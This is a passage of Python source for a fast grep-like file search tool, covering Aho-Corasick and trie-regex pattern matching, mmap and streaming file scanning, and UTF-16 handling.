    if line_len <= 1024:
        decoded = bytes(buf[ls:le]).decode("utf-8", errors="replace")
        spans = [(rel_hit, rel_hit + match_len)] if match_len else None
        return format_line_snippet(decoded, spans)

    win_start = max(ls, ls + rel_hit - 120)
    win_end = min(le, win_start + 360)
    if win_start > ls:
        for _ in range(3):
            if win_start < win_end and (buf[win_start] & 0xC0) == 0x80:
                win_start += 1
            else:
                break
    if win_end < le:
        for _ in range(3):
            if win_end < le and (buf[win_end] & 0xC0) == 0x80:
                win_end += 1
            else:
                break

    cleaned = sanitize_text(bytes(buf[win_start:win_end]).decode("utf-8", errors="replace"))
    if len(cleaned) > MAX_DISPLAY_LINE_CHARS:
        cleaned = cleaned[:MAX_DISPLAY_LINE_CHARS]
    prefix = "..." if win_start > ls else ""
    suffix = "..." if win_end < le else ""
    return f"{prefix}{cleaned}{suffix}"


# ---------------------------------------------------------------------------
# Competitive Programming Core: Aho-Corasick Automaton + Prefix-Trie Regex
# ---------------------------------------------------------------------------

class AhoCorasick:
    """
    Multi-pattern Aho-Corasick Automaton with BFS failure links and compressed
    dictionary output links.

    Complexity:
      - Build:  O(sum(|P_i|))
      - Search: O(N + Z), where N = text length, Z = total match occurrences
    """

    __slots__ = ("patterns", "goto", "fail", "out_id", "dict_link")

    def __init__(self, patterns: Sequence[bytes | str]) -> None:
        self.patterns: tuple[bytes | str, ...] = tuple(patterns)
        self.goto: list[dict[int | str, int]] = [{}]
        self.fail: list[int] = [0]
        self.out_id: list[int] = [-1]     # pattern index ending at this node, or -1
        self.dict_link: list[int] = [0]   # nearest suffix node with a pattern match

        for idx, pat in enumerate(self.patterns):
            if not pat:
                continue
            node = 0
            for ch in pat:
                nxt = self.goto[node].get(ch)
                if nxt is None:
                    nxt = len(self.goto)
                    self.goto[node][ch] = nxt
                    self.goto.append({})
                    self.fail.append(0)
                    self.out_id.append(-1)
                    self.dict_link.append(0)
                node = nxt
            if self.out_id[node] == -1:
                self.out_id[node] = idx

        # BFS to construct failure links and compressed dictionary links
        q: deque[int] = deque()
        for ch, nxt in self.goto[0].items():
            self.fail[nxt] = 0
            self.dict_link[nxt] = 0
            q.append(nxt)

        while q:
            u = q.popleft()
            f_u = self.fail[u]
            for ch, v in self.goto[u].items():
                f = f_u
                while f != 0 and ch not in self.goto[f]:
                    f = self.fail[f]
                f = self.goto[f].get(ch, 0)
                self.fail[v] = f
                self.dict_link[v] = f if self.out_id[f] != -1 else self.dict_link[f]
                q.append(v)

    def match_pattern_indices(self, text: bytes | str) -> list[int]:
        """Return deduplicated list of matching pattern indices in O(|text| + matches)."""
        if not self.patterns or not text:
            return []
        found_mask: set[int] = set()
        goto = self.goto
        fail = self.fail
        out_id = self.out_id
        dict_link = self.dict_link
        total_pats = len(self.patterns)

        state = 0
        for ch in text:
            while state != 0 and ch not in goto[state]:
                state = fail[state]
            state = goto[state].get(ch, 0)
            if out_id[state] != -1:
                found_mask.add(out_id[state])
            d = dict_link[state]
            while d != 0:
                found_mask.add(out_id[d])
                d = dict_link[d]
            if len(found_mask) == total_pats:
                break

        if not found_mask:
            return []
        return sorted(found_mask)


def _common_prefix_len(patterns: Sequence[bytes]) -> int:
    """Return length of longest common byte prefix across all patterns."""
    if len(patterns) <= 1:
        return len(patterns[0]) if patterns else 0
    first = patterns[0]
    plen = len(first)
    for pat in patterns[1:]:
        if len(pat) < plen:
            plen = len(pat)
        for i in range(plen):
            if pat[i] != first[i]:
                plen = i
                break
        if plen == 0:
            return 0
    return plen


def build_trie_regex_bytes(patterns: Sequence[bytes]) -> bytes:
    """
    Build a prefix-factored regex from literal byte patterns.
    Example: [b'hello', b'help', b'world'] -> b'hel(?:lo|p)|world'
    Collapses linear chains iteratively to avoid recursion depth limits and
    enables CPython SRE shared-prefix fastsearch optimization.
    """
    trie: dict[int, dict] = {}
    end_marker = -1
    for pat in patterns:
        node = trie
        for b in pat:
            node = node.setdefault(b, {})
        node[end_marker] = {}

    def emit(node: dict) -> bytes:
        parts: list[bytes] = []
        while True:
            has_end = end_marker in node
            children = [(k, v) for k, v in node.items() if k != end_marker]
            if not children:
                return b"".join(parts)
            if len(children) == 1 and not has_end:
                b, sub = children[0]
                parts.append(re.escape(bytes((b,))))
                node = sub
                continue
            alts = [re.escape(bytes((b,))) + emit(sub) for b, sub in children]
            body = b"|".join(alts)
            parts.append(b"(?:" + body + (b")?" if has_end else b")"))
            return b"".join(parts)

    if not trie:
        return b"(?!)"
    top_alts = [re.escape(bytes((b,))) + emit(sub) for b, sub in trie.items() if b != end_marker]
    return b"|".join(top_alts)


def build_trie_regex_str(patterns: Sequence[str]) -> str:
    """Prefix-factored Unicode str regex for non-ASCII case-insensitive matching."""
    trie: dict[str, dict] = {}
    end_marker = ""
    for pat in patterns:
        node = trie
        for ch in pat:
            node = node.setdefault(ch, {})
        node[end_marker] = {}

    def emit(node: dict) -> str:
        parts: list[str] = []
        while True:
            has_end = end_marker in node
            children = [(k, v) for k, v in node.items() if k != end_marker]
            if not children:
                return "".join(parts)
            if len(children) == 1 and not has_end:
                ch, sub = children[0]
                parts.append(re.escape(ch))
                node = sub
                continue
            alts = [re.escape(ch) + emit(sub) for ch, sub in children]
            body = "|".join(alts)
            parts.append(f"(?:{body})?" if has_end else f"(?:{body})")
            return "".join(parts)

    top_alts = [re.escape(ch) + emit(sub) for ch, sub in trie.items() if ch != end_marker]
    return "|".join(top_alts) if top_alts else "(?!)"


# ---------------------------------------------------------------------------
# Pattern Matcher
# ---------------------------------------------------------------------------

class PatternMatcher:
    """
    Hybrid search engine:
      - Fast C-level prefilter & exact line attribution:
          * Case-sensitive (or digit/symbol -i) <= 16 patterns without shared >=2B prefix:
            Active-offset C Two-Way / Boyer-Moore via buffer.find() in O(N) total
          * Shared >=2B prefix or > 16 patterns:
            Prefix-Trie compiled bytes regex (triggers SRE_INFO_PREFIX fastsearch)
          * Case-insensitive ASCII with letters:
            Fast C bytes.lower() + plain bytes.find() / plain trie regex (5-15x faster than re.IGNORECASE)
          * Case-insensitive Unicode:
            Prefix-Trie compiled str regex (re.IGNORECASE)
      - Exact multi-pattern attribution on matching lines & file/folder names:
          * Aho-Corasick Automaton (or C `in` check on long lines)
    """

    def __init__(
        self,
        queries: Sequence[str],
        ignore_case: bool = False,
        exact_space: bool = False,
    ) -> None:
        # Deduplicate queries preserving user order.
        # By default strip accidental leading/trailing spaces (" hello " -> "hello")
        # unless exact_space=True (-W / --exact-space) or the query is pure whitespace.
        seen: set[str] = set()
        unique_queries: list[str] = []
        for raw_q in queries:
            if not raw_q:
                continue
            q = raw_q if exact_space else (raw_q.strip() or raw_q)
            key = q.casefold() if ignore_case else q
            if key not in seen:
                seen.add(key)
                unique_queries.append(q)

        self.queries: tuple[str, ...] = tuple(unique_queries)
        self.ignore_case = ignore_case
        self.patterns_bytes: tuple[bytes, ...] = tuple(q.encode("utf-8") for q in self.queries)
        self.max_pattern_len: int = max((len(p) for p in self.patterns_bytes), default=0)
        self.all_ascii: bool = all(q.isascii() for q in self.queries)
        self.has_newline_in_pattern: bool = any(b"\n" in p or b"\r" in p for p in self.patterns_bytes)

        if ignore_case:
            lowered_str = [q.casefold() for q in self.queries]
            self.name_ac = AhoCorasick(lowered_str)
            if self.all_ascii:
                has_ascii_letters = any(
                    65 <= b <= 90 or 97 <= b <= 122
                    for p in self.patterns_bytes
                    for b in p
                )
                self.scan_patterns_bytes: tuple[bytes, ...] = tuple(p.lower() for p in self.patterns_bytes)
                self.use_lower_fastpath: bool = has_ascii_letters
                self.line_ac_bytes: AhoCorasick | None = AhoCorasick(self.scan_patterns_bytes)
                self.line_ac_str: AhoCorasick | None = None
                self.str_regex = None
                shared_pref = _common_prefix_len(self.scan_patterns_bytes)
                if not self.has_newline_in_pattern and (
                    len(self.scan_patterns_bytes) <= FIND_FASTPATH_MAX_PATTERNS
                    and not (len(self.scan_patterns_bytes) > 1 and shared_pref >= 2)
                ):
                    self.use_find_fastpath = True
                    self.byte_regex = None
                else:
                    self.use_find_fastpath = False
                    self.byte_regex = re.compile(
                        build_trie_regex_bytes(self.scan_patterns_bytes),
                        re.DOTALL,
                    )
            else:
                self.scan_patterns_bytes = ()
                self.use_lower_fastpath = False
                self.line_ac_bytes = None
                self.line_ac_str = AhoCorasick(lowered_str)
                self.use_find_fastpath = False
                self.byte_regex = None
                self.str_regex = re.compile(
                    build_trie_regex_str(self.queries),
                    re.IGNORECASE | re.DOTALL,
                )
        else:
            self.name_ac = AhoCorasick(self.queries)
            self.scan_patterns_bytes = self.patterns_bytes
            self.use_lower_fastpath = False
            self.line_ac_bytes = AhoCorasick(self.patterns_bytes)
            self.line_ac_str = None
            self.str_regex = None
            shared_pref = _common_prefix_len(self.patterns_bytes)
            if not self.has_newline_in_pattern and (
                len(self.patterns_bytes) <= FIND_FASTPATH_MAX_PATTERNS
                and not (len(self.patterns_bytes) > 1 and shared_pref >= 2)
            ):
                self.use_find_fastpath = True
                self.byte_regex = None
            else:
                self.use_find_fastpath = False
                self.byte_regex = re.compile(
                    build_trie_regex_bytes(self.patterns_bytes),
                    re.DOTALL,
                )

    def match_name(self, name: str) -> list[str]:
        """Return list of original queries matching a file or folder name."""
        if not name or not self.queries:
            return []
        target = name.casefold() if self.ignore_case else name
        idxs = self.name_ac.match_pattern_indices(target)
        return [self.queries[i] for i in idxs]

    def find_first_offset(self, buf: bytes | bytearray | mmap.mmap, start: int = 0) -> int:
        """
        Return byte offset of earliest match >= start, or -1 if none.
        Note: When use_lower_fastpath is True, caller must pass lowercased bytes
        (or use find_first_offset_raw).
        """
        if self.use_find_fastpath:
            best = -1
            n = len(buf)
            for pat in self.scan_patterns_bytes:
                end = min(n, best + len(pat) - 1) if best != -1 else n
                idx = buf.find(pat, start, end)
                if idx != -1 and (best == -1 or idx < best):
                    best = idx
                    if best == start:
                        return best
            return best

        if self.byte_regex is not None:
            m = self.byte_regex.search(buf, start)
            return m.start() if m is not None else -1

        return -1

    def find_first_offset_raw(self, raw_buf: bytes | bytearray | mmap.mmap, start: int = 0) -> int:
        """Find first offset in raw (un-lowercased) bytes/mmap (handles -i too)."""
        if self.use_lower_fastpath:
            chunk = raw_buf[start:] if isinstance(raw_buf, (bytes, bytearray)) else bytes(raw_buf[start:])
            idx = self.find_first_offset(chunk.lower(), 0)
            return (start + idx) if idx != -1 else -1
        return self.find_first_offset(raw_buf, start)

    def identify_line_queries(self, line_bytes: bytes, already_lowered: bool = False) -> list[str]:
        """Identify all queries matching a single matched line."""
        if len(self.queries) == 1:
            return [self.queries[0]]
        if self.line_ac_bytes is not None:
            target = line_bytes if (already_lowered or not self.use_lower_fastpath) else line_bytes.lower()
            if len(target) > 4096:
                return [
                    q for pat, q in zip(self.scan_patterns_bytes, self.queries)
                    if pat in target
                ]
            idxs = self.line_ac_bytes.match_pattern_indices(target)
            if idxs:
                return [self.queries[i] for i in idxs]
            return []
        # Unicode case-insensitive fallback
        text = line_bytes.decode("utf-8", errors="replace").casefold()
        assert self.line_ac_str is not None
        idxs = self.line_ac_str.match_pattern_indices(text)
        return [self.queries[i] for i in idxs]


# ---------------------------------------------------------------------------
# Search Options & Results
# ---------------------------------------------------------------------------

@dataclass(frozen=True, slots=True)
class SearchOptions:
    ignore_case: bool = False
    exact_space: bool = False
    follow_symlinks: bool = False
    include_binary: bool = False
    include_hidden: bool = True
    include_virtual: bool = False
    max_file_size: int = 0          # 0 = unlimited
    max_matches_per_file: int = 0   # 0 = unlimited
    threads_or_procs: int = 0       # 0 = auto


@dataclass(slots=True)
class LineMatch:
    line_no: int
    queries: tuple[str, ...]
    snippet: str


@dataclass(slots=True)
class BinaryMatch:
    offset: int
    queries: tuple[str, ...]


@dataclass(slots=True)
class FileScanResult:
    path: str
    line_matches: list[LineMatch]
    binary_match: BinaryMatch | None = None
    error: str | None = None
    permission_denied: bool = False


# ---------------------------------------------------------------------------
# Buffer & File Scanning Engine
# ---------------------------------------------------------------------------

def is_probably_binary(sample: bytes) -> bool:
    """
    Detect binary content using NUL byte check while allowing UTF-16 text with BOM.
    """
    if b"\x00" not in sample:
        return False
    if sample.startswith((b"\xff\xfe", b"\xfe\xff")):
        return False
    return True


def detect_utf16_bom(sample: bytes) -> str | None:
    """Return 'utf-16-le' or 'utf-16-be' if sample begins with a UTF-16 BOM, else None."""
    if sample.startswith(b"\xff\xfe") and not sample.startswith(b"\xff\xfe\x00\x00"):
        return "utf-16-le"
    if sample.startswith(b"\xfe\xff"):
        return "utf-16-be"
    return None


def _count_newlines(buf: bytes | bytearray | mmap.mmap, start: int, end: int) -> int:
    """Count b'\\n' in buf[start:end], supporting mmap.mmap without huge copies."""
    if end <= start:
        return 0
    if isinstance(buf, (bytes, bytearray)):
        return buf.count(b"\n", start, end)
    total = 0
    pos = start
    step = 4 * 1024 * 1024
    while pos < end:
        nxt = min(end, pos + step)
        total += bytes(buf[pos:nxt]).count(b"\n")
        pos = nxt
    return total


def _scan_plain_bytes_buffer(
    scan_buf: bytes | bytearray | mmap.mmap,
    orig_buf: bytes | bytearray | mmap.mmap,
    matcher: PatternMatcher,
    base_line: int = 1,
    max_matches: int = 0,
) -> list[LineMatch]:
    """
    Scan `scan_buf` (which equals `orig_buf` or `orig_buf.lower()` when -i is active)
    and extract exact 1-based line numbers + original-case snippets from `orig_buf`.
    """
    matches: list[LineMatch] = []
    n = len(scan_buf)
    if n == 0:
        return matches

    pos = 0
    line_no = base_line
    last_nl_pos = 0

    if matcher.use_find_fastpath:
        pats = matcher.scan_patterns_bytes
        qs = matcher.queries

        # Ultra-fast single-pattern path
        if len(pats) == 1:
            pat = pats[0]
            plen = len(pat)
            single_q = (qs[0],)
            while pos < n:
                hit = scan_buf.find(pat, pos)
                if hit == -1:
                    break
                ls = scan_buf.rfind(b"\n", 0, hit)
                ls = 0 if ls == -1 else ls + 1
                le = scan_buf.find(b"\n", hit)
                if le == -1:
                    le = n
                if ls > last_nl_pos:
                    line_no += _count_newlines(scan_buf, last_nl_pos, ls)
                    last_nl_pos = ls
                matches.append(LineMatch(
                    line_no=line_no,
                    queries=single_q,
                    snippet=extract_line_snippet(orig_buf, ls, le, hit - ls, plen),
                ))
                if max_matches and len(matches) >= max_matches:
                    break
                pos = le + 1
            return matches

        # Multi-pattern O(N) active-offset tracking (never rescans unmatched tail)
        active: list[tuple[bytes, str, int]] = []
        for pat, q in zip(pats, qs):
            h = scan_buf.find(pat, 0)
            if h != -1:
                active.append((pat, q, h))
        if not active:
            return matches

        while active:
            best_item = min(active, key=lambda it: it[2])
            hit = best_item[2]
            best_len = len(best_item[0])

            ls = scan_buf.rfind(b"\n", 0, hit)
            ls = 0 if ls == -1 else ls + 1
            le = scan_buf.find(b"\n", hit)
            if le == -1:
                le = n
            le_no_cr = le - 1 if (le > ls and scan_buf[le - 1] == 13) else le

            if ls > last_nl_pos:
                line_no += _count_newlines(scan_buf, last_nl_pos, ls)
                last_nl_pos = ls

            matched_qs = tuple(
                q for pat, q, h in active
                if h + len(pat) <= (le if pat.endswith(b"\r") else le_no_cr)
            )
            if matched_qs:
                matches.append(LineMatch(
                    line_no=line_no,
                    queries=matched_qs,
                    snippet=extract_line_snippet(orig_buf, ls, le, hit - ls, best_len),
                ))
                if max_matches and len(matches) >= max_matches:
                    break

            pos = le + 1
            if pos >= n:
                break

            next_active: list[tuple[bytes, str, int]] = []
            for pat, q, h in active:
                if h >= pos:
                    next_active.append((pat, q, h))
                else:
                    nh = scan_buf.find(pat, pos)
                    if nh != -1:
                        next_active.append((pat, q, nh))
            active = next_active

        return matches

    # Prefix-trie regex path
    byte_regex = matcher.byte_regex
    assert byte_regex is not None
    already_lowered = matcher.use_lower_fastpath
    while pos < n:
        m = byte_regex.search(scan_buf, pos)
        if m is None:
            break
        hit = m.start()
        ls = scan_buf.rfind(b"\n", 0, hit)
        ls = 0 if ls == -1 else ls + 1
        le = scan_buf.find(b"\n", hit)
        if le == -1:
            le = n

        if ls > last_nl_pos:
            line_no += _count_newlines(scan_buf, last_nl_pos, ls)
            last_nl_pos = ls

        if len(matcher.queries) == 1:
            matched_qs = matcher.queries
        else:
            slice_end = max(le, m.end()) if matcher.has_newline_in_pattern else le
            line_slice = bytes(scan_buf[ls:slice_end])
            if not matcher.has_newline_in_pattern:
                line_slice = line_slice.rstrip(b"\r")
            matched_qs = tuple(matcher.identify_line_queries(line_slice, already_lowered=already_lowered))

        if matched_qs:
            matches.append(LineMatch(
                line_no=line_no,
                queries=matched_qs,
                snippet=extract_line_snippet(orig_buf, ls, le, hit - ls, m.end() - hit),
            ))
            if max_matches and len(matches) >= max_matches:
                break

        pos = le + 1

    return matches


def _scan_mmap_chunked_lower(
    mm: mmap.mmap,
    matcher: PatternMatcher,
    base_line: int = 1,
    max_matches: int = 0,
) -> list[LineMatch]:
    """
    Scan a large mmap in newline-aligned ~4 MiB chunks with bytes.lower() + C find(),
    achieving 5-15x speedup over re.IGNORECASE while keeping memory bounded to ~4 MiB.
    """
    matches: list[LineMatch] = []
    n = len(mm)
    pos = 0
    cur_line = base_line

    while pos < n:
        target_end = min(n, pos + LOWER_CHUNK_SIZE)
        if target_end < n:
            nl = mm.find(b"\n", target_end)
            chunk_end = (nl + 1) if nl != -1 else n
        else:
            chunk_end = n

        raw_chunk = bytes(mm[pos:chunk_end])
        low_chunk = raw_chunk.lower()
        rem = (max_matches - len(matches)) if max_matches else 0
        found = _scan_plain_bytes_buffer(
            low_chunk, raw_chunk, matcher, base_line=cur_line, max_matches=rem
        )
        matches.extend(found)
        if max_matches and len(matches) >= max_matches:
            break
        cur_line += raw_chunk.count(b"\n")
        pos = chunk_end

    return matches


def _scan_str_regex_text(
    text: str,
    matcher: PatternMatcher,
    base_line: int = 1,
    max_matches: int = 0,
) -> list[LineMatch]:
    """Scan decoded Unicode text using compiled case-insensitive str_regex."""
    assert matcher.str_regex is not None
    matches: list[LineMatch] = []
    pos = 0
    line_no = base_line
    last_nl_pos = 0
    single_q = matcher.queries if len(matcher.queries) == 1 else None
    for m in matcher.str_regex.finditer(text):
        m_start = m.start()
        if m_start < pos:
            continue
        ls = text.rfind("\n", 0, m_start) + 1
        le = text.find("\n", m_start)
        if le == -1:
            le = len(text)
        line_no += text.count("\n", last_nl_pos, ls)
        last_nl_pos = ls
        raw_line = text[ls:le].rstrip("\r")
        matched_qs = single_q if single_q is not None else tuple(matcher.match_name(raw_line))
        if matched_qs:
            matches.append(LineMatch(
                line_no=line_no,
                queries=matched_qs,
                snippet=format_line_snippet(raw_line, [(m_start - ls, m.end() - ls)]),
            ))
            if max_matches and len(matches) >= max_matches:
                break
        pos = le + 1
    return matches


def _scan_mmap_chunked_unicode(
    mm: mmap.mmap,
    matcher: PatternMatcher,
    base_line: int = 1,
    max_matches: int = 0,
) -> list[LineMatch]:
    """Scan large mmap with Unicode -i in newline-aligned ~4 MiB chunks."""
    matches: list[LineMatch] = []
    n = len(mm)
    pos = 0
    cur_line = base_line

    while pos < n:
        target_end = min(n, pos + LOWER_CHUNK_SIZE)
        if target_end < n:
            nl = mm.find(b"\n", target_end)
            chunk_end = (nl + 1) if nl != -1 else n
        else:
            chunk_end = n

        raw_chunk = bytes(mm[pos:chunk_end])
        rem = (max_matches - len(matches)) if max_matches else 0
        text = raw_chunk.decode("utf-8", errors="replace")
        matches.extend(_scan_str_regex_text(text, matcher, base_line=cur_line, max_matches=rem))
        if max_matches and len(matches) >= max_matches:
            break
        cur_line += raw_chunk.count(b"\n")
        pos = chunk_end

    return matches


def scan_bytes_buffer(
    buf: bytes | bytearray | mmap.mmap,
    matcher: PatternMatcher,
    base_line: int = 1,
    max_matches: int = 0,
) -> list[LineMatch]:
    """
    Scan a byte buffer / mmap object and extract all matching lines with exact
    1-based line numbers using incremental C `count(b'\\n')` and zero full-file
    line splitting.
    """
    n = len(buf)
    if n == 0:
        return []

    # Unicode case-insensitive path (non-ASCII queries with -i)
    if matcher.str_regex is not None:
        if isinstance(buf, mmap.mmap) and n > LOWER_CHUNK_SIZE:
            return _scan_mmap_chunked_unicode(buf, matcher, base_line=base_line, max_matches=max_matches)
        text = bytes(buf).decode("utf-8", errors="replace")
        return _scan_str_regex_text(text, matcher, base_line=base_line, max_matches=max_matches)

    # ASCII case-insensitive fast path via C bytes.lower()
    if matcher.use_lower_fastpath:
        if isinstance(buf, mmap.mmap) and n > LOWER_CHUNK_SIZE:
            return _scan_mmap_chunked_lower(buf, matcher, base_line=base_line, max_matches=max_matches)
        orig = buf if isinstance(buf, (bytes, bytearray)) else bytes(buf)
        return _scan_plain_bytes_buffer(
            orig.lower(), orig, matcher, base_line=base_line, max_matches=max_matches
        )

    return _scan_plain_bytes_buffer(buf, buf, matcher, base_line=base_line, max_matches=max_matches)


def _scan_streaming(
    fd: int,
    matcher: PatternMatcher,
    max_matches: int = 0,
    max_total_bytes: int = 0,
) -> list[LineMatch]:
    """
    Stream a large (or 0-stat virtual) file in 8 MiB chunks, carrying over any
    incomplete trailing line so patterns spanning chunk boundaries are NEVER missed.
    """
    matches: list[LineMatch] = []
    carry = b""
    base_line = 1
    total_read = 0
    overlap = max(matcher.max_pattern_len - 1, 0)

    while True:
        to_read = STREAM_CHUNK_SIZE
        if max_total_bytes:
            rem = max_total_bytes - total_read
            if rem <= 0:
                break
            to_read = min(to_read, rem)

        chunk = os.read(fd, to_read)
        if not chunk:
            break
        total_read += len(chunk)

        data = carry + chunk if carry else chunk
        last_nl = data.rfind(b"\n")

        if last_nl != -1:
            complete_part = data[:last_nl + 1]
            carry = data[last_nl + 1:]
            remaining_limit = (max_matches - len(matches)) if max_matches else 0
            found = scan_bytes_buffer(
                complete_part, matcher, base_line=base_line, max_matches=remaining_limit
            )
            matches.extend(found)
            if max_matches and len(matches) >= max_matches:
                return matches
            base_line += complete_part.count(b"\n")
        else:
            # Extremely long single line without newline
            if len(data) >= MAX_LINE_CARRY:
                remaining_limit = (max_matches - len(matches)) if max_matches else 0
                found = scan_bytes_buffer(
                    data, matcher, base_line=base_line, max_matches=remaining_limit
                )
                matches.extend(found)
                if max_matches and len(matches) >= max_matches:
                    return matches
                carry = data[-overlap:] if overlap and len(data) >= overlap else (data if overlap else b"")
            else:
                carry = data

    if carry and (not max_matches or len(matches) < max_matches):
        remaining_limit = (max_matches - len(matches)) if max_matches else 0
        matches.extend(
            scan_bytes_buffer(carry, matcher, base_line=base_line, max_matches=remaining_limit)
        )

    return matches


def _scan_utf16_stream(
    fd: int,
    encoding: str,
    matcher: PatternMatcher,
    max_matches: int = 0,
) -> list[LineMatch]:
    """Stream a UTF-16LE/BE file (skipping 2-byte BOM), decoding cleanly to UTF-8."""
    matches: list[LineMatch] = []
    decoder = codecs.getincrementaldecoder(encoding)(errors="replace")
    bom_buf = b""
    bom_skipped = False
    utf8_carry = b""
    base_line = 1
    overlap = max(matcher.max_pattern_len - 1, 0)

    while True:
        chunk = os.read(fd, STREAM_CHUNK_SIZE)
        if not chunk:
            break
        if not bom_skipped:
            bom_buf += chunk
            if len(bom_buf) < 2:
                continue
            chunk = bom_buf[2:]
            bom_buf = b""
            bom_skipped = True
        if not chunk:
            continue

        decoded_str = decoder.decode(chunk, final=False)
        if not decoded_str:
            continue
        utf8_data = utf8_carry + decoded_str.encode("utf-8")
        last_nl = utf8_data.rfind(b"\n")
        if last_nl != -1:
            complete_part = utf8_data[:last_nl + 1]
            utf8_carry = utf8_data[last_nl + 1:]
            rem = (max_matches - len(matches)) if max_matches else 0
            matches.extend(scan_bytes_buffer(complete_part, matcher, base_line=base_line, max_matches=rem))
            if max_matches and len(matches) >= max_matches:
                return matches
            base_line += complete_part.count(b"\n")
        else:
            if len(utf8_data) >= MAX_LINE_CARRY:
                rem = (max_matches - len(matches)) if max_matches else 0
                matches.extend(scan_bytes_buffer(utf8_data, matcher, base_line=base_line, max_matches=rem))
                if max_matches and len(matches) >= max_matches:
                    return matches
                utf8_carry = utf8_data[-overlap:] if overlap and len(utf8_data) >= overlap else (utf8_data if overlap else b"")
            else:
                utf8_carry = utf8_data

    tail_str = decoder.decode(b"", final=True)
    if tail_str:
        utf8_carry += tail_str.encode("utf-8")
    if utf8_carry and (not max_matches or len(matches) < max_matches):
        rem = (max_matches - len(matches)) if max_matches else 0
        matches.extend(scan_bytes_buffer(utf8_carry, matcher, base_line=base_line, max_matches=rem))
    return matches


def _scan_binary_stream(fd: int, matcher: PatternMatcher) -> BinaryMatch | None:
    """Find first occurrence offset in a binary file without decoding lines."""
    carry = b""
    base_offset = 0
    overlap = max(matcher.max_pattern_len - 1, 0)

    while True:
        chunk = os.read(fd, STREAM_CHUNK_SIZE)
        if not chunk:
            break
        data = carry + chunk if carry else chunk
        hit = matcher.find_first_offset_raw(data, 0)
        if hit != -1:
            # Find which queries matched in local window around hit
            win_start = max(0, hit - matcher.max_pattern_len)
            win_end = min(len(data), hit + matcher.max_pattern_len * 2)
            qs = tuple(matcher.identify_line_queries(data[win_start:win_end]))
            if not qs:
                qs = matcher.queries
            return BinaryMatch(offset=base_offset - len(carry) + hit, queries=qs)

        base_offset += len(chunk)
        carry = data[-overlap:] if overlap and len(data) >= overlap else b""

    return None


def is_dangerous_virtual_path(path: str) -> bool:
    if path in DANGEROUS_VIRTUAL_PATHS:
        return True
    if path.startswith("/proc/") and path.endswith(DANGEROUS_PROC_SUFFIXES):
        return True
    return False


def _scan_binary_buffer(
    buf: bytes | bytearray | mmap.mmap,
    matcher: PatternMatcher,
    path: str,
    max_matches: int,
) -> FileScanResult:
    """Scan a known-binary small or mmapped buffer."""
    if matcher.str_regex is not None:
        line_matches = scan_bytes_buffer(buf, matcher, max_matches=max_matches)
        return FileScanResult(path=path, line_matches=line_matches)
    if matcher.use_lower_fastpath and isinstance(buf, mmap.mmap) and len(buf) > LOWER_CHUNK_SIZE:
        pos = 0
        n = len(buf)
        overlap = max(matcher.max_pattern_len - 1, 0)
        while pos < n:
            end = min(n, pos + LOWER_CHUNK_SIZE)
            chunk = bytes(buf[pos:end])
            hit = matcher.find_first_offset(chunk.lower(), 0)
            if hit != -1:
                win_s = max(0, hit - matcher.max_pattern_len)
                win_e = min(len(chunk), hit + matcher.max_pattern_len * 2)
                qs = tuple(matcher.identify_line_queries(chunk[win_s:win_e])) or matcher.queries
                return FileScanResult(
                    path=path,
                    line_matches=[],
                    binary_match=BinaryMatch(offset=pos + hit, queries=qs),
                )
            if end >= n:
                break
            pos = end - overlap
        return FileScanResult(path=path, line_matches=[])

    hit = matcher.find_first_offset_raw(buf, 0)
    if hit == -1:
        return FileScanResult(path=path, line_matches=[])
    win_s = max(0, hit - matcher.max_pattern_len)
    win_e = min(len(buf), hit + matcher.max_pattern_len * 2)
    qs = tuple(matcher.identify_line_queries(bytes(buf[win_s:win_e]))) or matcher.queries
    return FileScanResult(
        path=path,
        line_matches=[],
        binary_match=BinaryMatch(offset=hit, queries=qs),
    )


def scan_single_file(
    path: str,
    matcher: PatternMatcher,
    opts: SearchOptions,
    explicit_file: bool = False,
) -> FileScanResult:
    """Safely open and search a single file."""
    if is_dangerous_virtual_path(path):
        return FileScanResult(path=path, line_matches=[])

    open_flags = os.O_RDONLY
    if hasattr(os, "O_NOFOLLOW") and not opts.follow_symlinks and not explicit_file:
        open_flags |= os.O_NOFOLLOW
    if hasattr(os, "O_NONBLOCK"):
        open_flags |= os.O_NONBLOCK

    fd = -1
    try:
        fd = os.open(path, open_flags)
        st = os.fstat(fd)

        # NEVER read sockets, FIFOs, block devices, char devices, or directories
        if not stat.S_ISREG(st.st_mode):
            return FileScanResult(path=path, line_matches=[])

        size = st.st_size
        if opts.max_file_size and size > opts.max_file_size:
            return FileScanResult(path=path, line_matches=[])

        # 0-byte regular file on real disk: empty -> nothing to search.
        # On /proc or /sys, st_size is often 0 even with content.
        if size == 0:
            if path.startswith(("/proc/", "/sys/")):
                line_matches = _scan_streaming(
                    fd, matcher, max_matches=opts.max_matches_per_file, max_total_bytes=16 * 1024 * 1024
                )
                return FileScanResult(path=path, line_matches=line_matches)
            return FileScanResult(path=path, line_matches=[])

        # Small file: single read syscall
        if size <= SMALL_FILE_THRESHOLD:
            chunks: list[bytes] = []
            while True:
                part = os.read(fd, SMALL_FILE_THRESHOLD)
                if not part:
                    break
                chunks.append(part)
            data = chunks[0] if len(chunks) == 1 else b"".join(chunks)
            if not data:
                return FileScanResult(path=path, line_matches=[])

            utf16_enc = detect_utf16_bom(data[:4])
            if utf16_enc is not None:
                utf8_bytes = data[2:].decode(utf16_enc, errors="replace").encode("utf-8")
                line_matches = scan_bytes_buffer(utf8_bytes, matcher, max_matches=opts.max_matches_per_file)
                return FileScanResult(path=path, line_matches=line_matches)

            if is_probably_binary(data[:BINARY_PROBE_BYTES]):
                if not (opts.include_binary or explicit_file):
                    return FileScanResult(path=path, line_matches=[])
                return _scan_binary_buffer(data, matcher, path, opts.max_matches_per_file)

            line_matches = scan_bytes_buffer(data, matcher, max_matches=opts.max_matches_per_file)
            return FileScanResult(path=path, line_matches=line_matches)

        # Medium-to-large file: zero-copy mmap
        if size <= MMAP_FILE_THRESHOLD:
            utf16_enc_mmap: str | None = None
            try:
                mm = mmap.mmap(fd, 0, access=mmap.ACCESS_READ)
                try:
                    if hasattr(mmap, "MADV_SEQUENTIAL"):
                        try:
                            mm.madvise(mmap.MADV_SEQUENTIAL)
                        except OSError:
                            pass

                    probe = bytes(mm[:BINARY_PROBE_BYTES])
                    utf16_enc_mmap = detect_utf16_bom(probe[:4])
                    if utf16_enc_mmap is None:
                        if is_probably_binary(probe):
                            if not (opts.include_binary or explicit_file):
                                return FileScanResult(path=path, line_matches=[])
                            return _scan_binary_buffer(mm, matcher, path, opts.max_matches_per_file)

                        line_matches = scan_bytes_buffer(mm, matcher, max_matches=opts.max_matches_per_file)
